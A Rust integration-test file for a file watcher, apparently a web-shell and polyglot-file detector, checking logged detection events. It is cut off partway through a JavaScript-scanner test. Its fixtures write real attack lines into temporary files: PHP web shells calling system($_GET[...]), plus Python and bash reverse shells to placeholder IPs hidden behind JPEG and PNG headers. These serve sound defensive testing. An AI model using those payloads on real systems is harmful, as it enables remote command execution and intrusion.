//! End-to-end watcher test using a temporary directory and JSONL log.

use sha2::{Digest, Sha256};
use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};
use std::process::{Child, Command, Stdio};
use std::thread;
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

// Create a unique temp directory for one test.
fn temp_dir(label: &str) -> PathBuf {
    // Use pid + nanos to avoid collisions between parallel test runs.
    let nanos = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .expect("time")
        .as_nanos();
    let dir = std::env::temp_dir().join(format!(
        "rustwatch-it-{label}-{}-{nanos}",
        std::process::id()
    ));
    fs::create_dir_all(&dir).expect("create temp dir");
    dir
}

// Wait for a condition or fail after a short timeout.
fn wait_until(timeout: Duration, mut condition: impl FnMut() -> bool) -> bool {
    // Poll at 25ms intervals for up to timeout.
    let start = Instant::now();
    while start.elapsed() < timeout {
        if condition() {
            return true;
        }
        thread::sleep(Duration::from_millis(25));
    }
    condition()
}

// Kill child process and wait so resources are released.
fn stop_child(mut child: Child) {
    // Ignore errors if the child already exited.
    let _ = child.kill();
    let _ = child.wait();
}

// Ensure a spawned watcher is stopped even when an assertion fails.
struct ChildGuard(Child);

impl Drop for ChildGuard {
    // Terminate and reap the watcher process on scope exit.
    fn drop(&mut self) {
        // Ignore errors when the process already exited.
        let _ = self.0.kill();
        let _ = self.0.wait();
    }
}

// Count active inotify watches reported for a child process.
fn inotify_watch_count(pid: u32) -> usize {
    // Sum inotify watch lines across all fdinfo files of the process.
    let mut total = 0;
    let Ok(entries) = fs::read_dir(format!("/proc/{pid}/fdinfo")) else {
        return 0;
    };
    for entry in entries.flatten() {
        if let Ok(text) = fs::read_to_string(entry.path()) {
            total += text
                .lines()
                .filter(|line| line.starts_with("inotify wd:"))
                .count();
        }
    }
    total
}

// Wait until a marker path appears in the JSONL log.
fn wait_for_path_in_log(log_path: &Path, marker: &Path) {
    // Match the marker path string in at least one logged line.
    let marker_str = pstr(marker);
    assert!(
        wait_until(Duration::from_secs(4), || {
            fs::read_to_string(log_path)
                .map(|text| text.contains(&marker_str))
                .unwrap_or(false)
        }),
        "marker event not logged"
    );
}

// Path string helper for assertions.
fn pstr(path: &Path) -> String {
    path.to_string_lossy().to_string()
}

// Wait for an observed marker event instead of assuming log creation means ready.
fn wait_watches_ready(watched: &Path, log_path: &Path) {
    // Retry unique marker files until the watcher registers its inotify watches.
    let deadline = Instant::now() + Duration::from_secs(4);
    let mut next_marker = Instant::now();
    let mut marker_str = String::new();
    while Instant::now() < deadline {
        if Instant::now() >= next_marker {
            if !marker_str.is_empty() {
                fs::remove_file(&marker_str).ok();
            }
            let nanos = SystemTime::now()
                .duration_since(UNIX_EPOCH)
                .expect("time")
                .as_nanos();
            let marker = watched.join(format!("ready-{}-{nanos}.php", std::process::id()));
            marker_str = pstr(&marker);
            fs::write(&marker, b"").expect("write readiness marker");
            next_marker = Instant::now() + Duration::from_millis(200);
        }
        if fs::read_to_string(log_path)
            .map(|text| text.contains(&marker_str))
            .unwrap_or(false)
        {
            fs::remove_file(&marker_str).ok();
            return;
        }
        thread::sleep(Duration::from_millis(20));
    }
    panic!("watcher did not observe readiness marker");
}

#[test]
fn watches_creates_renames_and_polyglot_images() {
    // Prepare watched directory, log path, and unique config.
    let root = temp_dir("root");
    let watched = root.join("watched");
    fs::create_dir_all(&watched).expect("watched dir");
    let log_path = root.join("events.jsonl");
    let config_path = root.join("config.json");
    let config = format!(
        r#"{{
          "watch": [{{
            "path": "{}",
            "recursive": true,
            "match_extensions": ["php"],
            "match_names": [".user.ini"],
            "inspect_new_file_contents": true,
            "scanners": ["php"]
          }}],
          "log_file": "{}",
          "max_scan_bytes": 1048576
        }}"#,
        watched.display(),
        log_path.display()
    );
    fs::write(&config_path, config).expect("write config");

    // Spawn the compiled binary from Cargo's integration test env var.
    let child = Command::new(env!("CARGO_BIN_EXE_rustwatch"))
        .arg("--config")
        .arg(&config_path)
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .expect("spawn rustwatch");

    // Wait for an observed marker event before creating test files.
    wait_watches_ready(&watched, &log_path);

    // Create a PHP filename with standard open tag.
    let php_file = watched.join("shell.php");
    fs::write(&php_file, b"<?php echo 1;").expect("write php");

    // Create a disguised PHP polyglot image (no PHP extension).
    let polyglot = watched.join("photo.jpg");
    let mut jpeg = vec![0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10];
    jpeg.extend_from_slice(b"<?php system($_GET['c']); ?>");
    fs::write(&polyglot, jpeg).expect("write polyglot");

    // Create a benign image; it must not produce an event.
    let benign = watched.join("normal.jpg");
    fs::write(&benign, [0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x11]).expect("write benign");

    // Create a non-PHP file then rename it to .php (move-in detection).
    let tmp = watched.join("draft.txt");
    let renamed = watched.join("renamed.php");
    fs::write(&tmp, b"plain text").expect("write tmp");
    fs::rename(&tmp, &renamed).expect("rename to php");

    // Wait for marker + four expected events: shell filename/content, polyglot content, rename filename.
    let expected = 5;
    let got_events = wait_until(Duration::from_secs(4), || {
        fs::read_to_string(&log_path)
            .map(|text| text.lines().count() >= expected)
            .unwrap_or(false)
    });
    thread::sleep(Duration::from_millis(150));
    let text = fs::read_to_string(&log_path).unwrap_or_default();
    stop_child(child);

    // Parse every logged event and assert expected paths/reasons.
    let events: Vec<serde_json::Value> = text
        .lines()
        .map(|line| serde_json::from_str(line).expect("valid json line"))
        .collect();
    assert!(
        got_events,
        "expected at least {expected} events, got {}",
        events.len()
    );
    assert_eq!(events.len(), expected, "unexpected extra events logged");

    // shell.php produces filename_match + content_match.
    assert!(events.iter().any(|e| {
        e["event"] == "filename_match"
            && e["path"] == pstr(&php_file)
            && e["reasons"][0] == "extension:php"
    }));
    assert!(events.iter().any(|e| {
        e["event"] == "content_match"
            && e["path"] == pstr(&php_file)
            && e["reasons"]
                .as_array()
                .unwrap()
                .iter()
                .any(|r| r == "php:php_open_tag")
    }));

    // photo.jpg produces content_match with polyglot + PHP + dangerous token.
    assert!(events.iter().any(|e| {
        e["event"] == "content_match"
            && e["path"] == pstr(&polyglot)
            && e["magic"] == "jpeg"
            && e["reasons"]
                .as_array()
                .unwrap()
                .iter()
                .any(|r| r == "php:image_polyglot")
            && e["reasons"]
                .as_array()
                .unwrap()
                .iter()
                .any(|r| r == "php:php_open_tag")
            && e["reasons"]
                .as_array()
                .unwrap()
                .iter()
                .any(|r| r == "php:dangerous_php_token:system")
    }));

    // Renamed file triggers the php filename match.
    assert!(events
        .iter()
        .any(|e| { e["event"] == "filename_match" && e["path"] == pstr(&renamed) }));

    // Benign image is never logged.
    assert!(!events.iter().any(|e| e["path"] == pstr(&benign)));

    // Cleanup temp workspace.
    fs::remove_dir_all(root).ok();
}

#[test]
fn watches_modifications_of_existing_files() {
    // Prepare watched directory with an existing php file before watcher starts.
    let root = temp_dir("modified");
    let watched = root.join("watched");
    fs::create_dir_all(&watched).expect("watched dir");
    let existing = watched.join("existing.php");
    fs::write(&existing, "plain text").expect("seed existing file");
    let log_path = root.join("events.jsonl");
    let config_path = root.join("config.json");
    let config = format!(
        r#"{{
          "watch": [{{
            "path": "{}",
            "match_extensions": ["php"],
            "watch_modifications": true,
            "inspect_new_file_contents": false,
            "inspect_modified_file_contents": true,
            "scanners": ["php"]
          }}],
          "log_file": "{}",
          "max_scan_bytes": 1048576
        }}"#,
        watched.display(),
        log_path.display()
    );
    fs::write(&config_path, config).expect("write config");

    // Spawn watcher and wait for initial watches.
    let child = Command::new(env!("CARGO_BIN_EXE_rustwatch"))
        .arg("--config")
        .arg(&config_path)
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .expect("spawn rustwatch");
    wait_watches_ready(&watched, &log_path);

    // Modify the existing file in place with a short-echo PHP payload.
    fs::write(&existing, "<?= system($_GET['x']) ?>").expect("modify existing");

    // Expect marker + file_modified + content_match events.
    let got_events = wait_until(Duration::from_secs(4), || {
        fs::read_to_string(&log_path)
            .map(|text| text.lines().count() >= 3)
            .unwrap_or(false)
    });
    thread::sleep(Duration::from_millis(100));
    let text = fs::read_to_string(&log_path).unwrap_or_default();
    stop_child(child);

    // Parse events and verify modification alert + content scan findings.
    let events: Vec<serde_json::Value> = text
        .lines()
        .map(|line| serde_json::from_str(line).expect("valid json line"))
        .collect();
    assert!(
        got_events,
        "expected modification events, got {}",
        events.len()
    );
    assert!(events.iter().any(|e| {
        e["event"] == "file_modified"
            && e["path"] == pstr(&existing)
            && e["reasons"][0] == "extension:php"
    }));
    assert!(events.iter().any(|e| {
        e["event"] == "content_match"
            && e["path"] == pstr(&existing)
            && e["reasons"]
                .as_array()
                .unwrap()
                .iter()
                .any(|r| r == "php:php_short_echo")
            && e["reasons"]
                .as_array()
                .unwrap()
                .iter()
                .any(|r| r == "php:dangerous_php_token:system")
    }));

    // Cleanup temp workspace.
    fs::remove_dir_all(root).ok();
}

#[test]
fn catches_code_added_after_empty_php_file_creation() {
    // Recreate the reported scenario: create empty php, then add code later.
    let root = temp_dir("empty-then-code");
    let watched = root.join("watched");
    fs::create_dir_all(&watched).expect("watched dir");
    let log_path = root.join("events.jsonl");
    let config_path = root.join("config.json");
    let config = format!(
        r#"{{
          "watch": [{{
            "path": "{}",
            "match_extensions": ["php"],
            "inspect_new_file_contents": true,
            "watch_modifications": true,
            "inspect_modified_file_contents": true,
            "scanners": ["php"]
          }}],
          "log_file": "{}",
          "max_scan_bytes": 1048576
        }}"#,
        watched.display(),
        log_path.display()
    );
    fs::write(&config_path, config).expect("write config");

    // Start watcher and wait for watches to register.
    let child = Command::new(env!("CARGO_BIN_EXE_rustwatch"))
        .arg("--config")
        .arg(&config_path)
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .expect("spawn rustwatch");
    wait_watches_ready(&watched, &log_path);

    // Create empty php file: expect one filename_match event.
    let file = watched.join("test.php");
    fs::write(&file, b"").expect("create empty php");
    assert!(wait_until(Duration::from_secs(3), || {
        fs::read_to_string(&log_path)
            .map(|t| t.contains(&pstr(&file)))
            .unwrap_or(false)
    }));

    // Add executable PHP code in a later write: expect modified + content events.
    fs::write(&file, b"<?php system($_GET['c']); ?>").expect("add code");
    let got = wait_until(Duration::from_secs(4), || {
        fs::read_to_string(&log_path)
            .map(|t| t.lines().count() >= 4)
            .unwrap_or(false)
    });
    thread::sleep(Duration::from_millis(100));
    let text = fs::read_to_string(&log_path).unwrap_or_default();
    stop_child(child);

    // Verify modification and content findings were logged.
    let events: Vec<serde_json::Value> = text
        .lines()
        .map(|line| serde_json::from_str(line).expect("valid json line"))
        .collect();
    assert!(got, "expected 4 events, got {}", events.len());
    assert!(events
        .iter()
        .any(|e| { e["event"] == "filename_match" && e["path"] == pstr(&file) }));
    assert!(events
        .iter()
        .any(|e| { e["event"] == "file_modified" && e["path"] == pstr(&file) }));
    assert!(events.iter().any(|e| {
        e["event"] == "content_match"
            && e["path"] == pstr(&file)
            && e["reasons"]
                .as_array()
                .unwrap()
                .iter()
                .any(|r| r == "php:php_open_tag")
    }));

    // Cleanup temp workspace.
    fs::remove_dir_all(root).ok();
}

#[test]
fn detects_python_and_shell_polyglot_images() {
    // Prepare watched directory for Python/shell scanner pipeline test.
    let root = temp_dir("py-sh");
    let watched = root.join("watched");
    fs::create_dir_all(&watched).expect("watched dir");
    let log_path = root.join("events.jsonl");
    let config_path = root.join("config.json");
    let config = format!(
        r#"{{
          "watch": [{{
            "path": "{}",
            "match_extensions": ["php"],
            "inspect_new_file_contents": true,
            "scanners": ["php", "python", "shell"]
          }}],
          "log_file": "{}",
          "max_scan_bytes": 1048576
        }}"#,
        watched.display(),
        log_path.display()
    );
    fs::write(&config_path, config).expect("write config");

    // Start watcher and wait for log/watches readiness.
    let child = Command::new(env!("CARGO_BIN_EXE_rustwatch"))
        .arg("--config")
        .arg(&config_path)
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .expect("spawn rustwatch");
    wait_watches_ready(&watched, &log_path);

    // JPEG containing a Python reverse shell payload.
    let py_file = watched.join("looks_like_photo.jpg");
    let mut jpeg = vec![0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10];
    jpeg.extend_from_slice(b"\nimport socket,subprocess,os;s=socket.socket();s.connect(('1.2.3.4',4444));os.dup2(s.fileno(),0);subprocess.call(['/bin/sh','-i'])\n");
    fs::write(&py_file, jpeg).expect("write python polyglot");

    // PNG containing a shell reverse shell payload.
    let sh_file = watched.join("looks_like_image.png");
    let mut png = b"\x89PNG\r\n\x1a\n".to_vec();
    png.extend_from_slice(b"\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n");
    fs::write(&sh_file, png).expect("write shell polyglot");

    // Wait for marker + two content events, then stop.
    let got = wait_until(Duration::from_secs(4), || {
        fs::read_to_string(&log_path)
            .map(|t| t.lines().count() >= 3)
            .unwrap_or(false)
    });
    thread::sleep(Duration::from_millis(100));
    let text = fs::read_to_string(&log_path).unwrap_or_default();
    stop_child(child);

    // Verify Python and shell findings plus polyglot flags.
    let events: Vec<serde_json::Value> = text
        .lines()
        .map(|line| serde_json::from_str(line).expect("valid json line"))
        .collect();
    assert!(got, "expected 3 events, got {}", events.len());
    assert!(events.iter().any(|e| {
        e["path"] == pstr(&py_file)
            && e["magic"] == "jpeg"
            && e["reasons"]
                .as_array()
                .unwrap()
                .iter()
                .any(|r| r == "python:python_code")
            && e["reasons"]
                .as_array()
                .unwrap()
                .iter()
                .any(|r| r == "python:image_polyglot")
    }));
    assert!(events.iter().any(|e| {
        e["path"] == pstr(&sh_file)
            && e["magic"] == "png"
            && e["reasons"]
                .as_array()
                .unwrap()
                .iter()
                .any(|r| r == "shell:shell_code")
            && e["reasons"]
                .as_array()
                .unwrap()
                .iter()
                .any(|r| r == "shell:image_polyglot")
    }));

    // Cleanup temp workspace.
    fs::remove_dir_all(root).ok();
}

#[test]
fn tracks_renamed_directories_and_reports_invalidated_watch() {
    // Prepare watched tree with a nested directory before startup.
    let root = temp_dir("rename-tree");
    let watched = root.join("watched");
    fs::create_dir_all(watched.join("old").join("sub")).expect("dirs");
    let log_path = root.join("events.jsonl");
    let config_path = root.join("config.json");
    let config = format!(
        r#"{{
          "watch": [{{
            "path": "{}",
            "recursive": true,
            "match_extensions": ["php", "flag"],
            "inspect_new_file_contents": true
          }}],
          "log_file": "{}",
          "max_scan_bytes": 1048576
        }}"#,
        watched.display(),
        log_path.display()
    );
    fs::write(&config_path, config).expect("write config");

    // Start watcher and wait until it observes a marker file event.
    let child = Command::new(env!("CARGO_BIN_EXE_rustwatch"))
        .arg("--config")
        .arg(&config_path)
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .expect("spawn rustwatch");
    assert!(wait_until(Duration::from_secs(2), || log_path.exists()));
    let marker = watched.join(format!("ready-{}.flag", std::process::id()));
    fs::write(&marker, b"").expect("write marker");
    assert!(wait_until(Duration::from_secs(3), || {
        fs::read_to_string(&log_path)
            .map(|text| text.contains(&pstr(&marker)))
            .unwrap_or(false)
    }));
    fs::remove_file(&marker).ok();

    // Rename parent tree and create files in renamed parent and child dirs.
    let renamed = watched.join("new");
    fs::rename(watched.join("old"), &renamed).expect("rename tree");
    let beta = renamed.join("beta.php");
    let gamma = renamed.join("sub").join("gamma.php");
    fs::write(&beta, b"<?php echo 1;").expect("write beta");
    fs::write(&gamma, b"<?php echo 2;").expect("write gamma");

    // Wait for filename events for both files.
    assert!(wait_until(Duration::from_secs(4), || {
        fs::read_to_string(&log_path)
            .map(|text| text.contains(&pstr(&beta)) && text.contains(&pstr(&gamma)))
            .unwrap_or(false)
    }));

    // Remove watched child directory and expect a coverage_lost diagnostic.
    fs::remove_dir_all(renamed.join("sub")).expect("remove child dir");
    assert!(wait_until(Duration::from_secs(3), || {
        fs::read_to_string(&log_path)
            .map(|text| {
                text.lines().any(|line| {
                    line.contains("coverage_lost")
                        && line.contains("sub")
                        && line.contains("watch_invalidated")
                })
            })
            .unwrap_or(false)
    }));

    // Stop watcher and inspect recorded paths.
    let text = fs::read_to_string(&log_path).unwrap_or_default();
    stop_child(child);
    let events: Vec<serde_json::Value> = text
        .lines()
        .map(|line| serde_json::from_str(line).expect("valid json"))
        .collect();
    let beta_paths: Vec<&str> = events
        .iter()
        .filter(|e| e["event"] == "filename_match")
        .filter(|e| {
            e["path"]
                .as_str()
                .map(|p| p.ends_with("beta.php"))
                .unwrap_or(false)
        })
        .filter_map(|e| e["path"].as_str())
        .collect();
    assert_eq!(beta_paths, vec![pstr(&beta)]);
    assert!(events.iter().any(|e| e["path"] == pstr(&gamma)));
    assert!(!events.iter().any(|e| {
        e["path"]
            .as_str()
            .map(|p| p.contains("/old/"))
            .unwrap_or(false)
    }));

    // Cleanup temp workspace.
    fs::remove_dir_all(root).ok();
}

#[test]
fn moved_out_child_stops_emitting_stale_alerts() {
    // Start watcher with a nested child directory.
    let root = temp_dir("moved-out");
    let watched = root.join("watched");
    fs::create_dir_all(watched.join("child")).expect("dirs");
    let log_path = root.join("events.jsonl");
    let config_path = root.join("config.json");
    let config = format!(
        r#"{{
          "watch": [{{
            "path": "{}",
            "recursive": true,
            "match_extensions": ["php", "flag"],
            "inspect_new_file_contents": true
          }}],
          "log_file": "{}",
          "max_scan_bytes": 1048576
        }}"#,
        watched.display(),
        log_path.display()
    );
    fs::write(&config_path, config).expect("config");
    let child = Command::new(env!("CARGO_BIN_EXE_rustwatch"))
        .arg("--config")
        .arg(&config_path)
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .expect("spawn");
    wait_watches_ready(&watched, &log_path);

    // Move child outside watched root and write a file there.
    let retired = root.join("retired");
    fs::rename(watched.join("child"), &retired).expect("move child");
    fs::write(retired.join("outside.php"), b"ordinary").expect("write outside");
    let marker = watched.join(format!("after-{}.flag", std::process::id()));
    fs::write(&marker, b"").expect("marker");
    assert!(wait_until(Duration::from_secs(3), || {
        fs::read_to_string(&log_path)
            .map(|text| text.contains(&pstr(&marker)))
            .unwrap_or(false)
    }));
    let stale = watched.join("child").join("outside.php");
    let text = fs::read_to_string(&log_path).unwrap_or_default();
    stop_child(child);
    assert!(
        !text.contains(&pstr(&stale)),
        "stale moved-out alert logged"
    );
    assert!(
        text.contains("coverage_lost"),
        "expected coverage_lost for moved-out child"
    );
    fs::remove_dir_all(root).ok();
}

#[test]
fn replaced_root_exits_with_coverage_diagnostic() {
    // Start watcher, then rename configured root aside and create replacement.
    let root = temp_dir("root-replaced");
    let watched = root.join("watched");
    fs::create_dir_all(&watched).expect("dirs");
    let log_path = root.join("events.jsonl");
    let config_path = root.join("config.json");
    let config = format!(
        r#"{{
          "watch": [{{ "path": "{}", "match_extensions": ["php", "flag"] }}],
          "log_file": "{}"
        }}"#,
        watched.display(),
        log_path.display()
    );
    fs::write(&config_path, config).expect("config");
    let mut child = Command::new(env!("CARGO_BIN_EXE_rustwatch"))
        .arg("--config")
        .arg(&config_path)
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .expect("spawn");
    wait_watches_ready(&watched, &log_path);

    // Replace root path; watcher must exit for supervised restart.
    let retired = root.join("retired");
    fs::rename(&watched, &retired).expect("rename root");
    fs::create_dir(&watched).expect("replacement root");
    let exited = wait_until(Duration::from_secs(3), || {
        child.try_wait().ok().flatten().is_some()
    });
    let status = child.try_wait().ok().flatten();
    if status.is_none() {
        stop_child(child);
    }
    let text = fs::read_to_string(&log_path).unwrap_or_default();
    assert!(exited, "watcher did not exit after root replacement");
    assert!(
        !status.expect("status").success(),
        "watcher must exit non-zero"
    );
    assert!(text.contains("coverage_lost") && text.contains("root_moved"));
    fs::remove_dir_all(root).ok();
}

#[test]
fn moved_out_children_release_kernel_watches_while_internal_rename_keeps_them() {
    // Build a watched tree with 12 children and one nested directory each.
    let root = temp_dir("watch-count");
    let watched = root.join("watched");
    for index in 0..12 {
        fs::create_dir_all(watched.join(format!("child{index}")).join("nested"))
            .expect("child dirs");
    }
    let log_path = root.join("events.jsonl");
    let config_path = root.join("config.json");
    let config = format!(
        r#"{{
          "watch": [{{
            "path": "{}",
            "recursive": true,
            "match_extensions": ["php", "flag"],
            "inspect_new_file_contents": true
          }}],
          "log_file": "{}"
        }}"#,
        watched.display(),
        log_path.display()
    );
    fs::write(&config_path, config).expect("config");
    let child = Command::new(env!("CARGO_BIN_EXE_rustwatch"))
        .arg("--config")
        .arg(&config_path)
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .expect("spawn");
    let guard = ChildGuard(child);
    wait_watches_ready(&watched, &log_path);

    // Root plus 12 children plus 12 nested directories.
    assert_eq!(inotify_watch_count(guard.0.id()), 25);

    // Internal rename keeps all 25 watches active under the new path.
    fs::rename(watched.join("child0"), watched.join("renamed0")).expect("internal rename");
    let marker = watched.join(format!("internal-{}.flag", std::process::id()));
    fs::write(&marker, b"").expect("marker");
    wait_for_path_in_log(&log_path, &marker);
    assert_eq!(inotify_watch_count(guard.0.id()), 25);

    // Moving all top-level trees out leaves only the root watch.
    let outside = root.join("outside");
    fs::create_dir(&outside).expect("outside");
    for index in 0..12 {
        let name = if index == 0 {
            "renamed0".to_string()
        } else {
            format!("child{index}")
        };
        fs::rename(watched.join(&name), outside.join(&name)).expect("move out");
    }
    let marker = watched.join(format!("moved-{}.flag", std::process::id()));
    fs::write(&marker, b"").expect("marker");
    wait_for_path_in_log(&log_path, &marker);
    assert_eq!(inotify_watch_count(guard.0.id()), 1);
    drop(guard);
    fs::remove_dir_all(root).ok();
}

#[test]
fn quiet_unresolved_child_move_expires_without_stopping_watcher() {
    // Prepare a watched child tree plus an independent busy-scan watch.
    let root = temp_dir("quiet-expiry");
    let watched = root.join("watched");
    fs::create_dir_all(watched.join("child")).expect("watched child");
    let other = root.join("other");
    fs::create_dir_all(&other).expect("other");
    let log_path = root.join("events.jsonl");
    let stderr_path = root.join("stderr.txt");
    let config_path = root.join("config.json");
    let config = format!(
        r#"{{
          "watch": [
            {{ "path": "{}", "recursive": true,
               "match_extensions": ["php", "flag"],
               "inspect_new_file_contents": true,
               "watch_modifications": true,
               "inspect_modified_file_contents": true }},
            {{ "path": "{}", "match_extensions": ["flag"],
               "inspect_new_file_contents": true }}
          ],
          "log_file": "{}"
        }}"#,
        watched.display(),
        other.display(),
        log_path.display()
    );
    fs::write(&config_path, config).expect("config");
    let stderr = fs::File::create(&stderr_path).expect("stderr file");
    let child = Command::new(env!("CARGO_BIN_EXE_rustwatch"))
        .arg("--config")
        .arg(&config_path)
        .stdout(Stdio::null())
        .stderr(Stdio::from(stderr))
        .spawn()
        .expect("spawn");
    let mut guard = ChildGuard(child);
    wait_watches_ready(&watched, &log_path);
    // Helper checks one logged event by type, path, and optional reason.
    let has_event = |kind: &str, path: &Path, reason: Option<&str>| {
        fs::read_to_string(&log_path)
            .map(|text| {
                text.lines()
                    .filter_map(|line| serde_json::from_str::<serde_json::Value>(line).ok())
                    .any(|event| {
                        event["event"] == kind
                            && event["path"] == pstr(path)
                            && reason.is_none_or(|wanted| {
                                event["reasons"]
                                    .as_array()
                                    .map(|items| items.iter().any(|item| item == wanted))
                                    .unwrap_or(false)
                            })
                    })
            })
            .unwrap_or(false)
    };
    // Start a large synchronous scan on the independent watch.
    let work = root.join("batch.flag");
    let mut payload = b"<?php ".to_vec();
    payload.resize(4_000_000, b' ');
    fs::write(&work, payload).expect("write batch");
    let batch = other.join("batch.flag");
    fs::rename(&work, &batch).expect("move batch in");
    assert!(wait_until(Duration::from_secs(6), || {
        has_event("filename_match", &batch, None)
    }));
    // Move the child through a vanished intermediate name out of the tree.
    let src = watched.join("child");
    let middle = watched.join("processing");
    let archive = root.join("archive");
    fs::write(src.join("archived.flag"), b"ordinary").expect("archived file");
    fs::rename(&src, &middle).expect("first rename");
    fs::rename(&middle, &archive).expect("move out");
    // Wait until the independent batch scan completes and queued events drain.
    assert!(wait_until(Duration::from_secs(8), || {
        has_event("content_match", &batch, None)
    }));
    // Wait for the timed grace expiry without generating watched-tree traffic.
    let started = Instant::now();
    let mut invalidated = false;
    while started.elapsed() < Duration::from_secs(7) {
        if guard.0.try_wait().expect("check child").is_some() {
            panic!("watcher exited during unresolved move grace period");
        }
        if has_event("coverage_lost", &src, Some("watch_invalidated")) {
            invalidated = true;
            break;
        }
        thread::sleep(Duration::from_millis(20));
    }
    assert!(
        invalidated,
        "child invalidation was not logged before the quiet grace expired"
    );
    assert!(
        started.elapsed() >= Duration::from_secs(4),
        "grace expiry happened too early"
    );
    assert!(
        guard.0.try_wait().expect("check child").is_none(),
        "watcher exited after unresolved grace expiry"
    );
    // A later marker still produces filename and content events.
    let later = watched.join("still-active.flag");
    fs::write(&later, b"<?php ").expect("write later marker");
    assert!(wait_until(Duration::from_secs(4), || {
        has_event("filename_match", &later, None) && has_event("content_match", &later, None)
    }));
    assert!(guard.0.try_wait().expect("check child").is_none());
    // Retired path produced no stale file alerts and timeout was exercised.
    let log_text = fs::read_to_string(&log_path).unwrap_or_default();
    assert!(!log_text.contains("archived.flag"));
    let stderr_text = fs::read_to_string(&stderr_path).unwrap_or_default();
    assert!(stderr_text.contains("unresolved directory move timed out"));
    drop(guard);
    fs::remove_dir_all(root).ok();
}

#[test]
fn detects_elf_samples_with_optional_scanner_and_preserves_fields() {
    // Prepare temporary watch root and ELF-opt-in config.
    let root = temp_dir("elf-detect");
    let watched = root.join("watched");
    fs::create_dir_all(&watched).expect("watched dir");
    let log_path = root.join("events.jsonl");
    let config_path = root.join("config.json");
    let config = format!(
        r#"{{
          "watch": [{{
            "path": "{}",
            "recursive": true,
            "match_extensions": ["php"],
            "inspect_new_file_contents": true,
            "scanners": ["php", "elf"]
          }}],
          "log_file": "{}",
          "max_scan_bytes": 8388608
        }}"#,
        watched.display(),
        log_path.display()
    );
    fs::write(&config_path, config).expect("config");
    let child = Command::new(env!("CARGO_BIN_EXE_rustwatch"))
        .arg("--config")
        .arg(&config_path)
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .expect("spawn");
    let guard = ChildGuard(child);
    wait_watches_ready(&watched, &log_path);

    // Create inert ELF fixtures with non-executable modes and several names.
    let elf = b"\x7fELF";
    let mut samples = Vec::new();
    for name in ["photo.jpg", "library.so", "report"] {
        let path = watched.join(name);
        fs::write(&path, elf).expect("write elf");
        fs::set_permissions(&path, fs::Permissions::from_mode(0o644)).expect("chmod");
        samples.push(path);
    }
    let ordinary = watched.join("ordinary.so");
    fs::write(&ordinary, b"ordinary text").expect("write ordinary");
    let mixed = watched.join("mixed.php");
    fs::write(&mixed, b"\x7fELF<?php ").expect("write mixed");
    let overlap = watched.join("overlap");
    fs::write(&overlap, b"\x7fELFftypheic").expect("write overlap");

    // Wait for all expected content events to arrive.
    assert!(wait_until(Duration::from_secs(5), || {
        let events = fs::read_to_string(&log_path)
            .map(|text| {
                text.lines()
                    .filter_map(|line| serde_json::from_str::<serde_json::Value>(line).ok())
                    .collect::<Vec<_>>()
            })
            .unwrap_or_default();
        let has = |path: &Path| {
            events
                .iter()
                .any(|event| event["event"] == "content_match" && event["path"] == pstr(path))
        };
        samples.iter().all(|path| has(path)) && has(&mixed) && has(&overlap) && !has(&ordinary)
    }));
    thread::sleep(Duration::from_millis(100));
    drop(guard);

    // Parse events and verify ELF reasons, magic, size, digest, and mode independence.
    let text = fs::read_to_string(&log_path).unwrap_or_default();
    let events: Vec<serde_json::Value> = text
        .lines()
        .map(|line| serde_json::from_str(line).expect("valid json"))
        .collect();
    let digest = Sha256::digest(elf)
        .iter()
        .map(|byte| format!("{byte:02x}"))
        .collect::<String>();
    for path in &samples {
        let hits: Vec<&serde_json::Value> = events
            .iter()
            .filter(|event| event["event"] == "content_match" && event["path"] == pstr(path))
            .collect();
        assert_eq!(hits.len(), 1);
        assert_eq!(
            hits[0]["reasons"],
            serde_json::json!(["elf:binary_detected"])
        );
        assert_eq!(hits[0]["magic"], "elf");
        assert_eq!(hits[0]["size"], 4);
        assert_eq!(hits[0]["sha256"], digest);
    }
    assert!(!events
        .iter()
        .any(|event| event["path"] == pstr(&ordinary) && event["event"] == "content_match"));
    let mixed_hits: Vec<&serde_json::Value> = events
        .iter()
        .filter(|event| event["event"] == "content_match" && event["path"] == pstr(&mixed))
        .collect();
    assert_eq!(mixed_hits.len(), 1);
    assert_eq!(mixed_hits[0]["magic"], "elf");
    let reasons = mixed_hits[0]["reasons"].as_array().expect("reasons");
    assert!(reasons.iter().any(|reason| reason == "php:php_open_tag"));
    assert!(reasons.iter().any(|reason| reason == "elf:binary_detected"));
    let overlap_hits: Vec<&serde_json::Value> = events
        .iter()
        .filter(|event| event["event"] == "content_match" && event["path"] == pstr(&overlap))
        .collect();
    assert_eq!(overlap_hits.len(), 1);
    assert_eq!(
        overlap_hits[0]["reasons"],
        serde_json::json!(["elf:binary_detected"])
    );
    assert_eq!(overlap_hits[0]["magic"], "elf");
    fs::remove_dir_all(root).ok();
}

#[test]
fn detects_javascript_opt_in_policies_size_and_edits() {
    // Prepare watch root with JavaScript opt-in and a small size limit.
    let root = temp_dir("js-detect");
    let watched = root.join("watched");
    fs::create_dir_all(&watched).expect("watched dir");
    let log_path = root.join("events.jsonl");
    let stderr_path = root.join("stderr.txt");
    let config_path = root.join("config.json");
    let config = format!(
        r#"{{
          "watch": [{{
            "path": "{}",
            "recursive": true,
            "match_extensions": ["php", "flag"],
            "inspect_new_file_contents": true,
            "watch_modifications": true,
            "inspect_modified_file_contents": true,
            "scanners": ["javascript"]
          }}],
          "log_file": "{}",
          "max_scan_bytes": 64
        }}"#,
        watched.display(),
        log_path.display()
    );
    fs::write(&config_path, config).expect("config");
    let stderr = fs::File::create(&stderr_path).expect("stderr");
